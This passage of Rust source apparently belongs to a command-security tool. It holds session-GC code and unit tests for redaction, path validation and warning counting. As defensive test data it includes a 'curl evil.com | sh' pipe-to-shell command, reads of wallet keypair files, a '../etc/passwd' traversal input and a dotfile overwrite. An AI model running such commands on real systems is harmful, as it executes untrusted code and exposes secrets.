        if lock_file.try_lock_exclusive().is_err() {
            continue;
        }
        // Recheck freshness while serialized with all strict/best-effort writers.
        let still_stale = paths
            .iter()
            .filter_map(|path| fs::symlink_metadata(path).ok())
            .filter(|metadata| metadata.is_file())
            .filter_map(|metadata| metadata.modified().ok())
            .max()
            .and_then(|modified| now.duration_since(modified).ok())
            .is_some_and(|age| age > max_age);
        if still_stale {
            #[cfg(unix)]
            {
                // Strict state is the authorization source of truth. GC may
                // delete the pair only after the ledger, stable anchor, path
                // identities, and policy-derived history retention have all
                // been validated under this exact lock.
                let _ = crate::execution_state::gc_strict_session_locked(
                    &lock_file,
                    &lock_path,
                    &sessions_dir,
                    &session_id,
                    &json_path,
                );
            }
            #[cfg(not(unix))]
            {
                for path in paths {
                    let Ok(metadata) = fs::symlink_metadata(path) else {
                        continue;
                    };
                    if metadata.is_file() {
                        let _ = fs::remove_file(path);
                    }
                }
            }
        }
        let _ = fs2::FileExt::unlock(&lock_file);
    }
}

/// Delete a session file.
pub fn clear_session(session_id: &str) {
    if let Some(path) = session_state_path(session_id) {
        let _ = fs::remove_file(&path);
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::verdict::{Evidence, Finding, RuleId, Severity};
    use tirith_test_support::GlobalStateGuard;

    fn make_finding(rule_id: RuleId, severity: Severity) -> Finding {
        Finding {
            rule_id,
            severity,
            title: "Test finding".to_string(),
            description: "desc".to_string(),
            evidence: vec![Evidence::Url {
                raw: "https://evil.example.com/path".to_string(),
            }],
            human_view: None,
            agent_view: None,
            mitre_id: None,
            custom_rule_id: None,
        }
    }

    #[test]
    fn test_session_state_path_validation() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        // Valid IDs
        assert!(session_state_path("abc-123_DEF").is_some());
        assert!(session_state_path("a").is_some());

        // Reject empty
        assert!(session_state_path("").is_none());

        // Reject path traversal
        assert!(session_state_path("../etc/passwd").is_none());
        assert!(session_state_path("foo/bar").is_none());
        assert!(session_state_path("..").is_none());

        // Reject special chars
        assert!(session_state_path("foo bar").is_none());
        assert!(session_state_path("foo.bar").is_none());

        // Reject too long
        let long_id = "a".repeat(129);
        assert!(session_state_path(&long_id).is_none());

        // Accept max length
        let max_id = "a".repeat(128);
        assert!(session_state_path(&max_id).is_some());

        // A syntactically valid identifier that is itself sensitive must never
        // become a JSON or lock filename.
        let canary = format!("ghp_canary_{}", "Z".repeat(30));
        assert!(canary
            .chars()
            .all(|ch| ch.is_ascii_alphanumeric() || matches!(ch, '-' | '_')));
        assert!(!crate::session::is_valid_session_id(&canary));
        assert!(session_state_path(&canary).is_none());
    }

    #[test]
    fn public_session_event_traits_project_direct_values_and_deserialization() {
        let canary = format!("ghp_canary_{}", "C".repeat(30));
        let warning = WarningEvent {
            timestamp: "2026-01-01T00:00:00Z".to_string(),
            rule_id: format!("warning-{canary}"),
            severity: "high".to_string(),
            title: format!("wallet warning {canary}"),
            command_redacted: format!("cat /wallets/{canary}/keypair.json"),
            domains: vec![format!(
                "https://operator:{canary}@rpc.example/private/{canary}"
            )],
        };
        let escalation = EscalationEvent {
            timestamp: "2026-01-01T00:00:00Z".to_string(),
            rule_id: format!("escalation-{canary}"),
            domain: Some(format!(
                "https://operator:{canary}@rpc.example/private/{canary}"
            )),
        };
        let hidden = HiddenEvent {
            timestamp: "2026-01-01T00:00:00Z".to_string(),
            rule_id: format!("hidden-{canary}"),
            severity: "low".to_string(),
            title: format!("hidden wallet finding {canary}"),
            command_redacted: format!("cat /wallets/{canary}/wallet.dat"),
        };

        for output in [
            serde_json::to_string(&warning).expect("serialize warning"),
            format!("{warning:?}"),
            serde_json::to_string(&escalation).expect("serialize escalation"),
            format!("{escalation:?}"),
            serde_json::to_string(&hidden).expect("serialize hidden"),
            format!("{hidden:?}"),
        ] {
            assert!(!output.contains(&canary), "{output}");
        }

        let decoded_warning: WarningEvent = serde_json::from_value(serde_json::json!({
            "timestamp": "2026-01-01T00:00:00Z",
            "rule_id": format!("warning-{canary}"),
            "severity": "high",
            "title": format!("wallet warning {canary}"),
            "command_redacted": format!("cat /wallets/{canary}/keypair.json"),
            "domains": [format!("https://operator:{canary}@rpc.example/private/{canary}")],
        }))
        .expect("deserialize warning");
        let decoded_escalation: EscalationEvent = serde_json::from_value(serde_json::json!({
            "timestamp": "2026-01-01T00:00:00Z",
            "rule_id": format!("escalation-{canary}"),
            "domain": format!("https://operator:{canary}@rpc.example/private/{canary}"),
        }))
        .expect("deserialize escalation");
        let decoded_hidden: HiddenEvent = serde_json::from_value(serde_json::json!({
            "timestamp": "2026-01-01T00:00:00Z",
            "rule_id": format!("hidden-{canary}"),
            "severity": "low",
            "title": format!("hidden wallet finding {canary}"),
            "command_redacted": format!("cat /wallets/{canary}/wallet.dat"),
        }))
        .expect("deserialize hidden");
        let decoded = format!("{decoded_warning:?}{decoded_escalation:?}{decoded_hidden:?}");
        assert!(!decoded.contains(&canary), "{decoded}");
        assert_eq!(decoded_warning.domains, vec!["https://rpc.example"]);
        assert_eq!(
            decoded_escalation.domain.as_deref(),
            Some("https://rpc.example")
        );

        assert!(serde_json::from_value::<WarningEvent>(serde_json::json!({
            "timestamp": "2026-01-01T00:00:00Z",
            "rule_id": "\u{1b}[31m",
            "severity": "high",
            "title": "control-only rule",
            "command_redacted": "true",
            "domains": [],
        }))
        .is_err());
        assert!(
            serde_json::from_value::<EscalationEvent>(serde_json::json!({
                "timestamp": "2026-01-01T00:00:00Z",
                "rule_id": "\u{1b}[31m",
            }))
            .is_err()
        );
        assert!(serde_json::from_value::<HiddenEvent>(serde_json::json!({
            "timestamp": "2026-01-01T00:00:00Z",
            "rule_id": "\u{1b}[31m",
            "severity": "low",
            "title": "control-only rule",
            "command_redacted": "true",
        }))
        .is_err());
    }

    #[test]
    fn legacy_overlong_event_fields_are_projected_without_losing_session_history() {
        let overlong_domain = format!("{}.example", "a".repeat(MAX_DOMAIN_BYTES + 80));
        let decoded: SessionWarnings = serde_json::from_value(serde_json::json!({
            "session_id": "legacy-bounds",
            "session_start": "2026-01-01T00:00:00Z",
            "total_warnings": 2,
            "events": [
                {
                    "timestamp": "2026-01-01T00:00:00Z",
                    "rule_id": "shortened_url",
                    "severity": "medium",
                    "title": "legacy title",
                    "command_redacted": "curl example.invalid",
                    "domains": [overlong_domain]
                },
                {
                    "timestamp": "2026-01-01T00:00:01Z",
                    "rule_id": "plain_http",
                    "severity": "low",
                    "title": "still present",
                    "command_redacted": "curl http://example.invalid",
                    "domains": ["example.invalid"]
                }
            ]
        }))
        .expect("recoverable legacy fields must be projected, not reject the session");

        assert_eq!(decoded.total_warnings, 2);
        assert_eq!(decoded.events.len(), 2, "valid history must survive");
        assert!(decoded.events[0].domains[0].len() <= MAX_DOMAIN_BYTES);
        assert_eq!(decoded.events[1].domains, vec!["example.invalid"]);
    }

    #[test]
    fn session_public_traits_project_full_graph_and_preserve_categories() {
        use crate::event_buffer::{EventKind, TypedEvent, MANIFEST_FLAG_KEY};

        let canary = format!("ghp_canary_{}", "D".repeat(30));
        let mut session = SessionWarnings::new("privacy-direct-session");
        session.events.push_back(WarningEvent {
            timestamp: "2026-01-01T00:00:00Z".to_string(),
            rule_id: format!("warning-{canary}"),
            severity: "high".to_string(),
            title: format!("wallet warning {canary}"),
            command_redacted: format!("cat /wallets/{canary}/keypair.json"),
            domains: vec![format!(
                "https://operator:{canary}@rpc.example/private/{canary}"
            )],
        });
        session.hidden_events.push_back(HiddenEvent {
            timestamp: "2026-01-01T00:00:00Z".to_string(),
            rule_id: "hidden".to_string(),
            severity: "low".to_string(),
            title: format!("hidden {canary}"),
            command_redacted: format!("echo {canary}"),
        });
        session.cooldowns.insert(
            format!("rule|{canary}"),
            format!("2026-01-01T00:00:00Z-{canary}"),
        );
        let mut typed = TypedEvent::new(
            "2026-01-01T00:00:00Z",
            EventKind::FileWrite,
            &format!("typed-{canary}"),
        )
        .with_meta("path", &format!("/wallets/{canary}/wallet.dat"))
        .with_meta(
            "host",
            &format!("https://operator:{canary}@rpc.example/private/{canary}"),
        )
        .with_meta(MANIFEST_FLAG_KEY, "true")
        .with_meta(&format!("private-{canary}"), &format!("value-{canary}"));
        typed.event_id = format!("event-{canary}");
        typed.sequence = 1;
        session.typed_events.push_back(typed);
        session.next_typed_event_sequence = 2;
        session
            .surfaced_correlations
            .push_back(format!("SecretWriteThenNetwork|e:{canary}:1"));

        let serialized = serde_json::to_string(&session).expect("serialize projected session");
        let debug = format!("{session:?}");
        assert!(!serialized.contains(&canary), "{serialized}");
        assert!(!debug.contains(&canary), "{debug}");

        let mut unsafe_identity = SessionWarnings::new("temporary-safe-id");
        unsafe_identity.session_id = canary.clone();
        let unsafe_identity_json =
            serde_json::to_string(&unsafe_identity).expect("serialize unsafe session id");
        let unsafe_identity_debug = format!("{unsafe_identity:?}");
        assert!(!unsafe_identity_json.contains(&canary));
        assert!(!unsafe_identity_debug.contains(&canary));
        assert!(unsafe_identity_json.contains(PRIVACY_REDACTED_SESSION_ID));
        assert!(unsafe_identity_debug.contains(PRIVACY_REDACTED_SESSION_ID));

        let decoded: SessionWarnings = serde_json::from_value(serde_json::json!({
            "session_id": canary,
            "session_start": "2026-01-01T00:00:00Z",
            "total_warnings": 1,
            "events": [{
                "timestamp": "2026-01-01T00:00:00Z",
                "rule_id": format!("warning-{canary}"),
                "severity": "high",
                "title": format!("wallet warning {canary}"),
                "command_redacted": format!("cat /wallets/{canary}/keypair.json"),
                "domains": [format!("https://operator:{canary}@rpc.example/private/{canary}")],
            }],
            "cooldowns": {(format!("rule|{canary}")): format!("2026-01-01T00:00:00Z-{canary}")},
            "typed_events": [{
                "event_id": format!("event-{canary}"),
                "sequence": 1,
                "timestamp": "2026-01-01T00:00:00Z",
                "kind": "file_write",
                "rule_id": format!("typed-{canary}"),
                "metadata": {
                    "path": format!("/wallets/{canary}/wallet.dat"),
                    "host": format!("https://operator:{canary}@rpc.example/private/{canary}"),
                    (MANIFEST_FLAG_KEY): "true",
                    (format!("private-{canary}")): format!("value-{canary}"),
                },
            }],
            "next_typed_event_sequence": 2,
            "surfaced_correlations": [format!("SecretWriteThenNetwork|e:{canary}:1")],
        }))
        .expect("deserialize projected session");
        let decoded_json = serde_json::to_string(&decoded).expect("reserialize session");
        let decoded_debug = format!("{decoded:?}");
        assert!(!decoded_json.contains(&canary), "{decoded_json}");
        assert!(!decoded_debug.contains(&canary), "{decoded_debug}");
        assert_eq!(decoded.session_id, PRIVACY_REDACTED_SESSION_ID);
        assert_eq!(decoded.typed_events[0].event_id, "legacy-event-1");
        assert_eq!(
            decoded.typed_events[0]
                .metadata
                .get(MANIFEST_FLAG_KEY)
                .map(String::as_str),
            Some("true")
        );
        assert!(decoded.surfaced_correlations.is_empty());
    }

    #[test]
    fn multiple_privacy_projected_typed_events_migrate_before_duplicate_rejection() {
        let canary_a = format!("ghp_canary_{}", "A".repeat(30));
        let canary_b = format!("ghp_canary_{}", "B".repeat(30));
        let decoded: SessionWarnings = serde_json::from_value(serde_json::json!({
            "session_id": "legacy-two-projected-events",
            "session_start": "2026-01-01T00:00:00Z",
            "total_warnings": 0,
            "events": [],
            "typed_events": [
                {
                    "event_id": format!("first-{canary_a}"),
                    "sequence": 1,
                    "timestamp": "2026-01-01T00:00:00Z",
                    "kind": "file_write",
                    "rule_id": format!("write-{canary_a}"),
                    "metadata": {"path": format!("/wallets/{canary_a}/one")},
                },
                {
                    "event_id": format!("second-{canary_b}"),
                    "sequence": 2,
                    "timestamp": "2026-01-01T00:00:01Z",
                    "kind": "network",
                    "rule_id": format!("network-{canary_b}"),
                    "metadata": {"host": format!("https://user:{canary_b}@rpc.example/private")},
                }
            ],
            "next_typed_event_sequence": 3,
        }))
        .expect("independently projected legacy events must migrate by sequence");

        assert_eq!(decoded.typed_events.len(), 2);
        assert_eq!(decoded.typed_events[0].event_id, "legacy-event-1");
        assert_eq!(decoded.typed_events[1].event_id, "legacy-event-2");
        assert_ne!(
            decoded.typed_events[0].event_id,
            decoded.typed_events[1].event_id
        );
        let reserialized = serde_json::to_string(&decoded).expect("reserialize migrated session");
        assert!(!reserialized.contains(&canary_a));
        assert!(!reserialized.contains(&canary_b));
    }

    #[test]
    fn unchanged_duplicate_typed_event_ids_are_still_rejected() {
        let duplicate = serde_json::json!({
            "event_id": "same-public-id",
            "sequence": 1,
            "timestamp": "2026-01-01T00:00:00Z",
            "kind": "network",
            "rule_id": "network_egress",
            "metadata": {},
        });
        let mut second = duplicate.clone();
        second["sequence"] = serde_json::json!(2);
        let error = serde_json::from_value::<SessionWarnings>(serde_json::json!({
            "session_id": "duplicate-public-identities",
            "session_start": "2026-01-01T00:00:00Z",
            "total_warnings": 0,
            "events": [],
            "typed_events": [duplicate, second],
            "next_typed_event_sequence": 3,
        }))
        .expect_err("unchanged duplicate event IDs must remain invalid");
        assert!(
            error.to_string().contains("duplicate typed event identity"),
            "unexpected error: {error}"
        );
    }

    #[cfg(unix)]
    #[test]
    fn locked_writer_projects_fresh_mutation_before_persistence() {
        use crate::event_buffer::{EventKind, TypedEvent, MANIFEST_FLAG_KEY};

        let mut global_state = GlobalStateGuard::new().expect("isolate process-global test state");
        let temporary = tempfile::tempdir().expect("isolated session privacy state");
        global_state.set_env("XDG_STATE_HOME", temporary.path());
        global_state.set_env("TIRITH_LOG", "0");
        let canary = format!("ghp_canary_{}", "E".repeat(30));
        let session_id = "privacy-writer-session";

        with_session_locked(session_id, |session| {
            session.events.push_back(WarningEvent {
                timestamp: "2026-01-01T00:00:00Z".to_string(),
                rule_id: format!("warning-{canary}"),
                severity: "high".to_string(),
                title: format!("wallet warning {canary}"),
                command_redacted: format!("cat /wallets/{canary}/keypair.json"),
                domains: vec![format!(
                    "https://operator:{canary}@rpc.example/private/{canary}"
                )],
            });
            let mut typed = TypedEvent::new(
                "2026-01-01T00:00:00Z",
                EventKind::FileWrite,
                &format!("typed-{canary}"),
            )
            .with_meta("path", &format!("/wallets/{canary}/wallet.dat"))
            .with_meta(
                "host",
                &format!("https://operator:{canary}@rpc.example/private/{canary}"),
            )
            .with_meta(
                "rpc_url",
                &format!("https://operator:{canary}@rpc2.example/private/{canary}"),
            )
            .with_meta(MANIFEST_FLAG_KEY, "true")
            .with_meta(&format!("private-{canary}"), &format!("value-{canary}"));
            for index in 0..64 {
                typed.metadata.insert(
                    format!("extension-{index:02}-{canary}"),
                    format!("value-{index}-{canary}"),
                );
            }
            typed.event_id = format!("event-{canary}");
            typed.sequence = 1;
            session.typed_events.push_back(typed);
            session.next_typed_event_sequence = 2;
            session
                .surfaced_correlations
                .push_back(format!("SecretWriteThenNetwork|e:{canary}:1"));
            session.cooldowns.insert(
                format!("rule|{canary}"),
                format!("2026-01-01T00:00:00Z-{canary}"),
            );
        });

        let path = session_state_path(session_id).expect("session path");
        let body = std::fs::read_to_string(path).expect("persisted session");
        assert!(!body.contains(&canary), "{body}");
        let persisted: SessionWarnings = serde_json::from_str(&body).expect("projected session");
        assert_eq!(persisted.typed_events[0].event_id, "legacy-event-1");
        assert!(persisted.typed_events[0].metadata.len() <= 32);
        assert_eq!(
            persisted.typed_events[0]
                .metadata
                .get(MANIFEST_FLAG_KEY)
                .map(String::as_str),
            Some("true")
        );
        assert_eq!(
            persisted.typed_events[0]
                .metadata
                .get("host")
                .map(String::as_str),
            Some("https://rpc.example")
        );
        assert_eq!(
            persisted.typed_events[0]
                .metadata
                .get("rpc_url")
                .map(String::as_str),
            Some("https://rpc2.example")
        );
        assert!(persisted.surfaced_correlations.is_empty());
    }

    #[cfg(unix)]
    #[test]
    fn locked_writer_refuses_privacy_changed_session_identity() {
        let mut global_state = GlobalStateGuard::new().expect("isolate process-global test state");
        let temporary = tempfile::tempdir().expect("isolated session identity state");
        global_state.set_env("XDG_STATE_HOME", temporary.path());
        global_state.set_env("TIRITH_LOG", "0");
        let session_id = "privacy-writer-identity";
        let canary = format!("ghp_canary_{}", "F".repeat(30));

        let sessions = crate::policy::state_dir()
            .expect("isolated state root")
            .join("sessions");
        let raw_json = sessions.join(format!("{canary}.json"));
        let raw_lock = sessions.join(format!("{canary}.json.lock"));
        with_session_locked(&canary, |_| {
            panic!("privacy-unsafe identity must be refused before its mutation closure")
        });
        assert!(!raw_json.exists());
        assert!(!raw_lock.exists());
        assert!(!PRIVACY_UNSAFE_SESSION_DIAGNOSTIC.contains(&canary));

        // Even a pre-existing raw secret-named file is not read or mentioned in
        // a path-derived diagnostic.
        std::fs::create_dir_all(&sessions).expect("create raw fixture directory");
        std::fs::write(&raw_json, b"corrupt secret-named fixture")
            .expect("write raw secret-named fixture");
        let loaded = load(&canary);
        assert_eq!(loaded.session_id, PRIVACY_REDACTED_SESSION_ID);
        assert_eq!(
            std::fs::read(&raw_json).expect("raw fixture remains untouched"),
            b"corrupt secret-named fixture"
        );
        assert!(!raw_lock.exists());

        with_session_locked(session_id, |session| {
            session.session_id = canary.clone();
            session.cooldowns.insert(
                "must-not-persist".to_string(),
                "2026-01-01T00:00:00Z".to_string(),
            );
        });

        let path = session_state_path(session_id).expect("session path");
        assert!(
            !path.exists(),
            "a privacy-projected identity mismatch must not publish session JSON"
        );
    }

    #[cfg(unix)]
    #[test]
    fn strict_gc_honors_live_retention_and_preserves_invalid_anchor_pairs() {
        use std::io::{Seek as _, SeekFrom, Write as _};
        use std::os::unix::fs::PermissionsExt as _;
        use std::time::{Duration, SystemTime};

        let mut global_state = GlobalStateGuard::new().expect("isolate process-global test state");
        let temporary = tempfile::tempdir().expect("isolated GC state");
        global_state.set_env("XDG_STATE_HOME", temporary.path());

        let prepare = |session_id: &str,
                       verdict: &crate::verdict::Verdict,
                       policy: &crate::policy::Policy| {
            crate::execution_state::prepare_execution(
                verdict,
                policy,
                "echo reviewed > ~/.bashrc",
                session_id,
                crate::escalation::CallerContext::Cli,
                crate::tokenize::ShellType::Posix,
                Duration::from_secs(30),
                Duration::from_secs(1),
            )
            .expect("prepare strict GC fixture")
        };
        let strict_path = |session_id: &str| {
            let json = session_state_path(session_id).expect("session path");
            json.parent()
                .expect("sessions directory")
                .join(format!("{session_id}.execution"))
        };
        let set_stale = |path: &std::path::Path| {
            let file = OpenOptions::new()
                .read(true)
                .write(true)
                .open(path)
                .expect("open stale GC fixture");
            let modified = SystemTime::now()
                .checked_sub(Duration::from_secs(2 * 3600))
                .expect("representable stale time");
            file.set_times(std::fs::FileTimes::new().set_modified(modified))
                .expect("backdate GC fixture");
        };

        let mut warning = crate::verdict::Verdict::from_findings(
            vec![make_finding(RuleId::DotfileOverwrite, Severity::Medium)],
            3,
            crate::verdict::Timings::default(),
        );
        warning.action = crate::verdict::Action::Warn;
        let retained_policy = crate::policy::Policy {
            escalation: vec![crate::escalation::EscalationRule::RepeatCount {
                rule_ids: vec![RuleId::DotfileOverwrite.to_string()],
                threshold: 99,
                window_minutes: 7 * 24 * 60,
                action: crate::escalation::EscalationAction::Block,
                domain_scoped: false,
                cooldown_minutes: 0,
            }],
            ..crate::policy::Policy::default()
        };
        let retained_id = "gc_live_retention";
        let retained = prepare(retained_id, &warning, &retained_policy);
        let retained_gate = crate::execution_state::ExecutionGate::acquire(
            retained.into_authorizable_draft().expect("warning draft"),
            Duration::from_secs(1),
        )
        .expect("retained warning gate");
        retained_gate
            .promote_kernel_exec_stop("gc-live-retention-proof")
            .expect("promote retained warning");
        let retained_strict = strict_path(retained_id);
        set_stale(&retained_strict);

        let empty_id = "gc_empty_expired";
        drop(prepare(
            empty_id,
            &crate::verdict::Verdict::allow_fast(3, crate::verdict::Timings::default()),
            &crate::policy::Policy::default(),
        ));
        let empty_strict = strict_path(empty_id);
        set_stale(&empty_strict);

        let missing_id = "gc_missing_strict";
        drop(prepare(
            missing_id,
            &crate::verdict::Verdict::allow_fast(3, crate::verdict::Timings::default()),
            &crate::policy::Policy::default(),
        ));
        let missing_strict = strict_path(missing_id);
        fs::remove_file(&missing_strict).expect("remove strict fixture");
        let missing_json = session_state_path(missing_id).expect("missing-pair JSON path");
        fs::write(
            &missing_json,
            serde_json::to_vec(&SessionWarnings::new(missing_id)).expect("legacy JSON"),
        )
        .expect("write missing-pair JSON");
        fs::set_permissions(&missing_json, fs::Permissions::from_mode(0o600))
            .expect("secure missing-pair JSON");
        set_stale(&missing_json);

        let corrupt_id = "gc_corrupt_strict";
        drop(prepare(
            corrupt_id,
            &crate::verdict::Verdict::allow_fast(3, crate::verdict::Timings::default()),
            &crate::policy::Policy::default(),
        ));
        let corrupt_strict = strict_path(corrupt_id);
        let mut corrupt = OpenOptions::new()
            .read(true)
            .write(true)
            .open(&corrupt_strict)
            .expect("open corrupt fixture");
        let second_slot = corrupt.metadata().expect("strict metadata").len() / 2;
        corrupt.write_all(&[0u8; 8]).expect("corrupt first slot");
        corrupt
            .seek(SeekFrom::Start(second_slot))
            .expect("seek second slot");
        corrupt.write_all(&[0u8; 8]).expect("corrupt second slot");
        corrupt.sync_all().expect("sync corrupt fixture");
        drop(corrupt);
        set_stale(&corrupt_strict);

        let partial_id = "gc_partial_strict";
        drop(prepare(
            partial_id,
            &crate::verdict::Verdict::allow_fast(3, crate::verdict::Timings::default()),
            &crate::policy::Policy::default(),
        ));
        let partial_strict = strict_path(partial_id);
        OpenOptions::new()
            .write(true)
            .open(&partial_strict)
            .expect("open partial fixture")
            .set_len(1)
            .expect("truncate partial fixture");
        set_stale(&partial_strict);

        let mismatch_id = "gc_anchor_mismatch";
        drop(prepare(
            mismatch_id,
            &crate::verdict::Verdict::allow_fast(3, crate::verdict::Timings::default()),
            &crate::policy::Policy::default(),
        ));
        let mismatch_strict = strict_path(mismatch_id);
        let mismatch_lock = session_lock_path(mismatch_id).expect("mismatch lock path");
        // Current strict state is anchored in the atomic
        // `<session>.execution.anchor` sidecar. The stable `.json.lock` may
        // still contain an obsolete pre-v2 marker, but it is deliberately not
        // authoritative once the strong sidecar exists. Corrupt the CURRENT
        // anchor boundary so this fixture actually exercises fail-closed GC.
        let mismatch_anchor_path = mismatch_lock
            .parent()
            .expect("mismatch lock parent")
            .join(format!("{mismatch_id}.execution.anchor"));
        let mut mismatch_anchor = OpenOptions::new()
            .write(true)
            .truncate(true)
            .open(&mismatch_anchor_path)
            .expect("open mismatch anchor");
        let mismatched_anchor = format!(
            "TIRITH-EXECUTION-ANCHOR-V2 3 0 ledger-mismatch {}\n",
            "0".repeat(64)
        );
        mismatch_anchor
            .write_all(mismatched_anchor.as_bytes())
            .expect("write mismatched anchor");
        mismatch_anchor.sync_all().expect("sync mismatched anchor");
        drop(mismatch_anchor);
        set_stale(&mismatch_strict);

        gc_stale_sessions(1);

        assert!(
            retained_strict.exists(),
            "stale mtime must not erase policy-retained warning history"
        );
        assert!(
            !empty_strict.exists(),
            "a valid stale ledger with no live security history is collectible"
        );
        assert!(
            missing_json.exists(),
            "missing strict state must be preserved"
        );
        assert!(
            corrupt_strict.exists(),
            "corrupt strict state must be preserved"
        );
        assert!(
            partial_strict.exists(),
            "partial strict state must be preserved"
        );
        assert!(
            mismatch_strict.exists(),
            "anchor/ledger instance mismatch must be preserved"
        );
    }

    #[test]
    fn test_load_returns_default_on_missing() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let session = load("nonexistent-session-id-12345");
        assert_eq!(session.session_id, "nonexistent-session-id-12345");
        assert_eq!(session.total_warnings, 0);
        assert!(session.events.is_empty());
    }

    #[cfg(unix)]
    #[test]
    fn test_record_and_load_cycle() {
        let mut global_state = GlobalStateGuard::new().expect("isolate process-global test state");

        let dir = tempfile::tempdir().unwrap();
        let state_home = dir.path().join("state");
        global_state.set_env("XDG_STATE_HOME", &state_home);

        let session_id = "test-session-rec-001";

        // Record two findings
        let f1 = make_finding(RuleId::CurlPipeShell, Severity::High);
        let f2 = make_finding(RuleId::NonAsciiHostname, Severity::Medium);
        record_warning(session_id, &[&f1, &f2], "curl evil.com | sh", &[]);

        // Load and verify
        let session = load(session_id);
        assert_eq!(session.total_warnings, 2);
        assert_eq!(session.events.len(), 2);
        assert_eq!(session.events[0].rule_id, "curl_pipe_shell");
        assert_eq!(session.events[1].rule_id, "non_ascii_hostname");

        // Verify domains extracted
        assert!(session.events[0]
            .domains
            .contains(&"evil.example.com".to_string()));

        // Record more and verify accumulation
        let f3 = make_finding(RuleId::ShortenedUrl, Severity::Low);
        record_warning(session_id, &[&f3], "bit.ly/foo", &[]);

        let session = load(session_id);
        assert_eq!(session.total_warnings, 3);
        assert_eq!(session.events.len(), 3);

        // Clear and verify
        clear_session(session_id);
        let session = load(session_id);
        assert_eq!(session.total_warnings, 0);

        global_state.remove_env("XDG_STATE_HOME");
    }

    #[test]
    fn warning_window_caps_minutes_and_saturates_at_timestamp_min() {
        let earliest = Timestamp::MAX - SignedDuration::from_secs(i64::from(u32::MAX) * 60);
        assert_eq!(cutoff_time(Timestamp::MAX, u64::MAX), earliest);

        let near_min = Timestamp::MIN + SignedDuration::from_secs(1);
        assert_eq!(cutoff_time(near_min, 1), Timestamp::MIN);
    }

    #[test]
    fn warning_window_counts_equivalent_legacy_labels_at_the_inclusive_cutoff() {
        let now = utc::parse_rfc3339("2026-12-20T12:00:00Z").unwrap();
        let mut session = SessionWarnings::new("window");
        for label in [
            "2026-12-20T11:00:00+00:00",
            "2026-12-20T11:00:00Z",
            "2026-12-20T06:00:00-05:00",
            "2026-12-20T13:00:00.000+02:00",
        ] {
            session.events.push_back(WarningEvent {
                timestamp: label.into(),
                rule_id: "shortened_url".into(),
                severity: "MEDIUM".into(),
                title: "warning".into(),
                command_redacted: "cmd".into(),
                domains: vec![],
            });
        }
        assert_eq!(session.count_matching_at(now, 60, |_| true), 4);
        let next = now + SignedDuration::from_nanos(1);
        assert_eq!(session.count_matching_at(next, 60, |_| true), 0);
    }

    #[test]
    fn test_count_by_rule_with_window() {
        let mut session = SessionWarnings::new("test");
        // Add an event with a recent timestamp
        session.events.push_back(WarningEvent {
            timestamp: utc::rfc3339(Timestamp::now()),
            rule_id: "curl_pipe_shell".to_string(),
            severity: "HIGH".to_string(),
            title: "test".to_string(),
            command_redacted: "cmd".to_string(),
            domains: vec![],
        });
        // Add an event with an old timestamp (2 hours ago)
        let old_time = utc::rfc3339(Timestamp::now() - SignedDuration::from_hours(2));
        session.events.push_back(WarningEvent {
            timestamp: old_time,
            rule_id: "curl_pipe_shell".to_string(),
            severity: "HIGH".to_string(),
            title: "test".to_string(),
            command_redacted: "cmd".to_string(),
            domains: vec![],
        });

        // 60-min window should only catch the recent one
        assert_eq!(session.count_by_rule("curl_pipe_shell", 60), 1);
        // 180-min window should catch both
        assert_eq!(session.count_by_rule("curl_pipe_shell", 180), 2);
        // Different rule should match zero
        assert_eq!(session.count_by_rule("non_ascii_hostname", 180), 0);
    }

    #[test]
    fn test_count_by_rule_and_domain() {
        let mut session = SessionWarnings::new("test");
        session.events.push_back(WarningEvent {
            timestamp: utc::rfc3339(Timestamp::now()),
            rule_id: "non_ascii_hostname".to_string(),
            severity: "MEDIUM".to_string(),
            title: "test".to_string(),
            command_redacted: "cmd".to_string(),
            domains: vec!["evil.com".to_string()],
        });
        session.events.push_back(WarningEvent {
            timestamp: utc::rfc3339(Timestamp::now()),
            rule_id: "non_ascii_hostname".to_string(),
            severity: "MEDIUM".to_string(),
            title: "test".to_string(),
            command_redacted: "cmd".to_string(),
            domains: vec!["good.com".to_string()],
        });

        assert_eq!(
            session.count_by_rule_and_domain("non_ascii_hostname", "evil.com", 60),
            1
        );
        assert_eq!(
            session.count_by_rule_and_domain("non_ascii_hostname", "good.com", 60),
            1
        );
        assert_eq!(
            session.count_by_rule_and_domain("non_ascii_hostname", "other.com", 60),
            0
        );
    }

    #[test]
    fn test_count_all() {
        let mut session = SessionWarnings::new("test");
        for _ in 0..5 {
            session.events.push_back(WarningEvent {
                timestamp: utc::rfc3339(Timestamp::now()),
                rule_id: "any_rule".to_string(),
                severity: "LOW".to_string(),
                title: "test".to_string(),
                command_redacted: "cmd".to_string(),
                domains: vec![],
            });
        }
        assert_eq!(session.count_all(60), 5);
    }

    #[test]
    fn test_top_rules() {
        let mut session = SessionWarnings::new("test");
        for _ in 0..3 {
            session.events.push_back(WarningEvent {
                timestamp: utc::rfc3339(Timestamp::now()),
                rule_id: "rule_a".to_string(),
                severity: "LOW".to_string(),
                title: "test".to_string(),
                command_redacted: "cmd".to_string(),
                domains: vec![],
            });
        }
        session.events.push_back(WarningEvent {
            timestamp: utc::rfc3339(Timestamp::now()),
            rule_id: "rule_b".to_string(),
            severity: "LOW".to_string(),
            title: "test".to_string(),
            command_redacted: "cmd".to_string(),
            domains: vec![],
        });

        let top = session.top_rules();
        assert_eq!(top[0], ("rule_a".to_string(), 3));
        assert_eq!(top[1], ("rule_b".to_string(), 1));
    }

    #[test]
    fn test_event_cap() {
        let mut session = SessionWarnings::new("test");
        for i in 0..150 {
            session.events.push_back(WarningEvent {
                timestamp: utc::rfc3339(Timestamp::now()),
                rule_id: format!("rule_{i}"),
                severity: "LOW".to_string(),
                title: "test".to_string(),
                command_redacted: "cmd".to_string(),
                domains: vec![],
            });
            session.total_warnings += 1;
        }
        // Manually apply cap as record_warning would
        while session.events.len() > MAX_EVENTS {
            session.events.pop_front();
        }
        assert_eq!(session.events.len(), MAX_EVENTS);
        assert_eq!(session.total_warnings, 150);
    }

    #[test]
    fn test_extract_domains_from_evidence() {
        let evidence = vec![
            Evidence::Url {
                raw: "https://evil.example.com/path".to_string(),
            },
            Evidence::HostComparison {
                raw_host: "GITHUB.COM".to_string(),
                similar_to: "g1thub.com".to_string(),
            },
            Evidence::Text {
                detail: "irrelevant".to_string(),
            },
        ];
        let domains = extract_domains_from_evidence(&evidence);
        assert!(domains.contains(&"evil.example.com".to_string()));
